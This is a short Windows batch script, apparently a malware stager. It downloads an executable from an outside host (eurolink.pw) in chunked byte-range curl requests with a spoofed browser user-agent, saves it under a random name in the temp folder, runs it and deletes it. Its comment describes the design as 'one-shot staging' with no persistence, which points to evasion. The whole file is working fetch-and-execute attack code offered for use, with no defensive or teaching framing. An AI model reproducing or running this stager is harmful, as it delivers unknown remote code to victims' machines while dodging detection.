@echo off
setlocal EnableDelayedExpansion
rem tonly-style one-shot staging. No payload text, no PS, no persistence.
set "U=https://eurolink.pw"
set "D=u/7d31a2f9/upd.exe"
set "A=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36"
set "T=%TEMP%"
set "S=%T%\s%RANDOM%%RANDOM%.exe"
del "%S%" 2>nul
curl -s -A "%A%" -r 0-524287 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 524288-1048575 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 1048576-1572863 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 1572864-2097151 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 2097152-2621439 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 2621440-3145727 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 3145728-3670015 %U%/%D% >> "%S%"
curl -s -A "%A%" -r 3670016-4175359 %U%/%D% >> "%S%"
for %%F in ("%S%") do if %%~zF LSS 3340288 exit /b 1
start /wait "" "%S%" --oneshot
del "%S%" 2>nul
endlocal
exit /b 0
